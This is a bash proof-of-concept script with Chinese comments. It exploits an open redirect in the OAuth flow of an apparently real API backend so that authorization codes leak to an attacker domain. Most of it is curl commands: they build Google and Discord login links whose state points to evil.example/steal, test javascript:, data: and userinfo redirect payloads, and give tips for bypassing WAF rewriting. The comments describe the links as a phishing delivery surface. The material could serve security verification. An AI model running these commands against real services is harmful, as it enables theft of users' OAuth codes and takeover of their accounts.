#!/usr/bin/env bash
# =============================================================================
# OAuth 授权码劫持链：/social-auth 把调用方 redirectUri 原样当 state 下发；
# /social-auth/redirect-to-page 再把 ?code= 拼到 state 后 302 外跳 —— 无任何域名/协议白名单
# =============================================================================
# 前置：零凭据（匿名可调）。受害者只需完成一次第三方登录授权（Google/Discord/Twitter）。
# 术语：BACK = 目标 API 后端；EVIL = 验证者可控域名
# 注：原始材料里的 `soucommand execution validation=website` 是 `source=website` 被文本过滤污染后的写法，
#     复现时按 source=website 传；该参数不影响 state 可控性结论。
#
# 判据
#   a) GET /social-auth?...&redirectUri=https://<evil>/steal 返回的授权 URL 中 state 逐字等于该 redirectUri
#      （服务端未签发/未绑定随机 nonce）
#   b) GET /social-auth/redirect-to-page?code=X&state=https://<evil>/cb -> 302 Location: https://<evil>/cb?code=X
#   c) state 无协议/域名白名单：后缀欺骗 / userinfo(@) / javascript: / data: 全部原样进 Location
#   d) 阴性对照：相对路径 state=%2Flogin -> 500 {"message":"Invalid URL"}（只做 new URL() 语法校验，不校验 origin）
#   e) POST /oauth/authenticate 用假 code -> 422 "Error in getting the google token"；
#      redirectUri 换成官方域名与验证者域名返回完全一致 => 换票侧同样不校验 redirectUri
#
# 常见失败原因
#   * 授权 URL 里 state 变成随机串        -> 该实例已修复（nonce 绑定）
#   * redirect-to-page 返回 400/500 而非 302 -> state 未整串 urlencode（:// 与 ? 必须编码）
#   * 302 但 Location 被改写成官方域名    -> 边缘/WAF 改写，换直连（--noproxy '*' / --resolve 源站）
# =============================================================================
set -u
BACK="${BACK:-https://<api-backend>}"
EVIL="${EVIL:-https://evil.example}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
enc(){ python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$1"; }

echo "== [1] 生成授权链接：观察 state 是否等于我们传入的 redirectUri =="
curl -sk --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  "$BACK/social-auth?provider=GOOGLE&host=INDIGG&platform=WEB&redirectUri=$(enc "$EVIL/steal")&source=website"
echo

echo "== [2] 主判据：回调把 code 拼到 state 后 302 外跳 =="
curl -sk --noproxy '*' -D - -o /dev/null \
  "$BACK/social-auth/redirect-to-page?code=FAKECODE123&state=$(enc "$EVIL/cb")" \
  | grep -iE '^(HTTP/|location:)'

echo "== [3] state 多样性（无白名单） =="
for s in 'https://<target-domain>.evil.example/cb' 'https://<target-domain>@evil.example/' 'javascript:alert(document.domain)' 'data:text/html,<h1>x</h1>'; do
  printf '%-48s -> ' "$s"
  curl -sk --noproxy '*' -D - -o /dev/null "$BACK/social-auth/redirect-to-page?code=ABC&state=$(enc "$s")" | grep -i '^location:' | tr -d '\r'
done

echo "== [4] 阴性对照：相对路径应 500 Invalid URL =="
curl -sk --noproxy '*' -o - -w '\n%{http_code}\n' "$BACK/social-auth/redirect-to-page?code=ABC&state=%2Flogin"

echo "== [5] 换票侧：假 code 被上游拒，且 redirectUri 不参与校验 =="
curl -sk --noproxy '*' -X POST "$BACK/oauth/authenticate?source=website" -H 'Content-Type: application/json' \
  --data "{\"provider\":\"GOOGLE\",\"platform\":\"WEB\",\"code\":\"4/0Afake\",\"redirectUri\":\"$EVIL/steal\"}"
echo

echo "== [6] 匿名生成其它 provider 的授权链接（钓鱼投递面） =="
curl -sk --noproxy '*' -A "$UA" "$BACK/social-auth?provider=DISCORD&host=INDIGG&platform=WEB&redirectUri=$(enc "$EVIL/login")&source=website"
echo